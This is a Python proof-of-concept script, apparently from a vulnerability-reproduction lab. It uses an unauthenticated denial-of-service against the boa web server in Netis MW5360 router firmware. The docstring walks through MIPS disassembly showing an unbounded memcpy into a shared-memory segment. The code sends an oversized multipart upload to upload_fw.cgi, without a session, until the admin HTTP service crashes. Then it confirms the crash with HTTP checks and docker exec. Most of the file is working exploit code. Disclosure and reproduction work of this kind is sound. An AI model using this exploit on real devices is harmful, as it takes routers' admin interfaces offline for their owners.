#!/usr/bin/env python3
"""VULN-mw5360-17 - Netis Systems MW5360 V1.0.1.7563 unauthenticated remote DoS:
the multipart upload limit for upload_fw.cgi (0x800000) is larger than the
SysV shared-memory segment boa allocates for the upload (0x7bac00), and the
data is memcpy()d to shm_base + offset without a bound check -> the vendor boa
process segfaults and the whole HTTP admin service dies (CWE-787 out-of-bounds
write -> CWE-400/DoS).

Chain, all in the vendor MIPS binaries (unmodified):

  vendor /bin/boa (MIPS32-LE, base 0x400000):
    0x408178  ftok("/tmp/upfile", 0xe04)                    (string 0x410e08)
    0x408188  lui  $s2, 0x7b
    0x408190  ori  $a1, $s2, 0xac00     -> segment size = 0x7bac00
    0x408194  addiu $a2, $zero, 0x7b6  -> 0666|IPC_CREAT|IPC_EXCL
    0x40819c  shmget(key, 0x7bac00, 0x7b6)                  (PLT 0x412e10)
    0x408228  shmat(shmid, 0, 0)  -> stored at global 0x6980 (shm base)
    0x4083a4  lw  $t8, 0xb8($s0)        ; running offset (total bytes so far)
    0x4083a8  move $a2, $s1             ; chunk length
    0x4083ac  jal 0x412cc0              ; memcpy
    0x4083b0  addu $a0, $a0, $t8        ; dst = shm_base + offset  (delay slot)
  -> memcpy(shm_base + offset, buf, len) with no upper bound.

  The only size gate is *after* that copy:
    0x4083e4  slti $t8, $s4, 0x6001     ; < 0x6001 -> ok for every URL
    0x408404  strstr(uri, "upload_config") -> abort (-2)
    0x408410  lui $t8, 0x80
    0x408414  addiu $t8, $t8, 1         ; 0x800001
    0x408418  slt  $s4, $s4, $t8        ; < 0x800001 -> continue
    0x408428  strstr(uri, "upload_fw")  -> abort (-2)

  So for /cgi-bin/upload_fw.cgi the multipart body may be up to 0x800000
  bytes while the shm segment is only 0x7bac00 (mapped page-rounded to
  0x7bb000).  The copy therefore runs past the mapping:
    - total body == 0x7bb000 exactly: copy fits, the CGI child later dies
      reading the unterminated payload (response headers only, server alive);
    - total body >= 0x7bb001: SIGSEGV in boa itself; the listening process is
      gone and every HTTP request fails with connection refused.

  upload_fw.cgi is table entry 4 of IGD_CGI_FUN_MAP (0x43a8c0,
  {"upload_fw.cgi", 0x41a940, flags 3}); IGD_GetCgiHandler (0x407900)
  returns the handler before any session check when (flags & 2) is set, and
  the upload is parsed by boa before the CGI even runs.  No Cookie is sent.

What this PoC proves (all checks must hold for PASS):
  1. no session used: skk_get routerState reports "login_flag":"0";
  2. baseline: GET /login.html -> 200;
  3. control: a multipart upload with content size 0x7baf00 (total body
     0x7baf9a < 0x7bb000, just under the mapped segment size) is processed
     normally -> 200 and body ["131"]["131"], and /login.html is still 200
     (so the boundary is the segment size, not "any big upload");
  4. trigger: a multipart upload with content size 0x7baf6a (total body
     0x7bb004, just past the page-rounded 0x7bb000 segment) gets no HTTP
     response at all;
  5. after the trigger: GET /login.html fails (connection error) and the
     container no longer has a live "/qemu-mipsel-static /bin/boa" process
     (only zombies remain) - the HTTP admin service is down.

The container observation (ps) uses `docker exec`; the image publishes only
80/tcp.  That is a lab helper, documented in the report.

Usage:
    python3 poc/vuln-mw5360-17-unauth-boa-upload-overflow-dos.py --target http://127.0.0.1:56269
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-17-unauth-boa-upload-overflow-dos.py --target 127.0.0.1 --port 56269
"""
import argparse
import json
import os
import re
import socket
import subprocess
import sys
import time
import traceback
import urllib.error
import urllib.request

STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
UPLOAD_PATH = "/cgi-bin/upload_fw.cgi"
BOUNDARY = "----NetisReproBnd"

# shm segment: shmget(..., 0x7bac00, ...) -> page-rounded mapping 0x7bb000
SEG_SIZE = 0x7bac00
MAP_SIZE = 0x7bb000
CTRL_CONTENT = 0x7baf00      # total body 0x7baf9a < 0x7bb000  (control, must work)
TRIG_CONTENT = 0x7baf6a      # total body 0x7bb004 > 0x7bb000  (trigger, must kill boa)


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, f"<request failed: {e}>"


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, f"docker ps failed: {e}"
    for line in r.stdout.splitlines():
        if f":{port}->" in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    """Run a shell command inside the container (lab observation helper)."""
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, text=True, timeout=20)
        return r.returncode, (r.stdout or "") + (r.stderr or "")
    except Exception as e:
        return 1, f"docker exec failed: {e}"


def build_body(content_len, fill=b"A"):
    head = (f"--{BOUNDARY}\r\n"
            f'Content-Disposition: form-data; name="update"; filename="fw.bin"\r\n'
            f"Content-Type: application/octet-stream\r\n\r\n").encode()
    tail = f"\r\n--{BOUNDARY}--\r\n".encode()
    return head + fill * content_len + tail


def raw_upload(host, port, content_len, read_timeout=20):
    """POST a multipart body to upload_fw.cgi over a raw socket (no Cookie).

    Returns (response_bytes, error_string).  A crash closes the connection
    with no response, which is not an exception for us.
    """
    body = build_body(content_len)
    n = nonce()
    lines = [
        f"POST {UPLOAD_PATH} HTTP/1.1",
        f"Host: {host}:{port}",
        f"Content-Type: multipart/form-data; boundary={BOUNDARY}",
        f"Content-Length: {len(body)}",
        "Connection: close",
    ]
    if n:
        lines.append(f"X-Repro-Nonce: {n}")
    req = ("\r\n".join(lines) + "\r\n\r\n").encode()
    out = b""
    err = ""
    try:
        s = socket.create_connection((host, port), timeout=10)
        s.settimeout(read_timeout)
        s.sendall(req)
        sent = 0
        while sent < len(body):
            sent += s.send(body[sent:sent + 65536])
        while True:
            d = s.recv(65536)
            if not d:
                break
            out += d
        s.close()
    except Exception as e:
        err = f"{type(e).__name__}: {e}"
    return out, err


def server_alive(host, port, tries=1):
    """GET /login.html; return the last HTTP status (0 = connection failed)."""
    st = 0
    for i in range(tries):
        st, _ = http_request(f"http://{host}:{port}/login.html", timeout=5)
        if st == 200:
            return 200
        if i + 1 < tries:
            time.sleep(0.5)
    return st


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print(f"REPRO_VERDICT: {verdict} {evidence}")
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None, help="lab docker container name (auto-detected)")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = f"http://{host}:{port}"
    n = nonce()
    print(f"target={base} nonce={n or '-'}")

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print(f"[FAIL] find container for port {port}: {why}")
            finish("UNVERIFIED", f"cannot locate lab container publishing port {port}: {why}")
    print(f"container={container}")

    checks = Checks()

    # --- 1. no session used ------------------------------------------------
    st, body = http_request(f"{base}{STATE_QUERY}")
    lf = "?"
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
    if m:
        lf = m.group(1)
    checks.add("unauthenticated: routerState login_flag=0 (no Cookie sent)",
               st == 200 and lf == "0", f"HTTP {st} login_flag={lf}")

    # --- 2. baseline -------------------------------------------------------
    st = server_alive(host, port)
    checks.add("baseline: GET /login.html -> 200", st == 200, f"HTTP {st}")

    # --- 3. control: just below the mapped segment size --------------------
    ctrl_total = len(build_body(CTRL_CONTENT))
    resp, err = raw_upload(host, port, CTRL_CONTENT)
    ctrl_ok = (b"200" in resp.split(b"\r\n", 1)[0] and b'["131"]' in resp)
    st_after_ctrl = server_alive(host, port)
    checks.add(f"control: upload total 0x{ctrl_total:x} (< 0x{MAP_SIZE:x}) -> 200 [\"131\"] and server alive",
               ctrl_ok and st_after_ctrl == 200,
               f"resp={len(resp)}B {resp[-40:]!r} err={err!r} login_after={st_after_ctrl}")

    # --- 4. trigger: 1 byte past the page-rounded shm map ------------------
    trig_content = TRIG_CONTENT
    trig_total = len(build_body(trig_content))
    print(f"trigger: content=0x{trig_content:x} total=0x{trig_total:x} "
          f"(shm seg 0x{SEG_SIZE:x}, mapped 0x{MAP_SIZE:x})")
    resp, err = raw_upload(host, port, trig_content)
    checks.add(f"trigger: upload total 0x{trig_total:x} (> mapped shm 0x{MAP_SIZE:x}) -> no HTTP response",
               len(resp) == 0,
               f"resp={len(resp)}B err={err!r}")

    # --- 5. the HTTP admin service is dead ---------------------------------
    st_dead = server_alive(host, port, tries=3)
    checks.add("after trigger: GET /login.html fails (connection error)", st_dead == 0,
               f"HTTP {st_dead}")

    rc, psout = dexe(container, "ps 2>/dev/null || ps -ef 2>/dev/null")
    # a live boa shows as "/qemu-mipsel-static /bin/boa"; a dead one is a
    # zombie shown as "[qemu-mipsel-sta]" and never contains "/bin/boa"
    checks.add("after trigger: no live /bin/boa process in container (only zombies)",
               ("/bin/boa" not in psout), f"ps tail={psout.strip().splitlines()[-6:]!r}")

    if args.json:
        print(json.dumps({"checks": checks.items, "container": container},
                         ensure_ascii=False, indent=2))

    ev = (f"unauth POST {UPLOAD_PATH} with multipart body 0x{trig_total:x} bytes "
          f"(boa shm size 0x7bac00, mapped 0x7bb000; upload_fw limit 0x800001) "
          f"-> no response, /login.html HTTP {st_dead}, boa gone; "
          f"control 0x{ctrl_total:x} -> 200 [\"131\"] alive; login_flag=0")
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", f"PoC 异常: {type(e).__name__}: {e}")
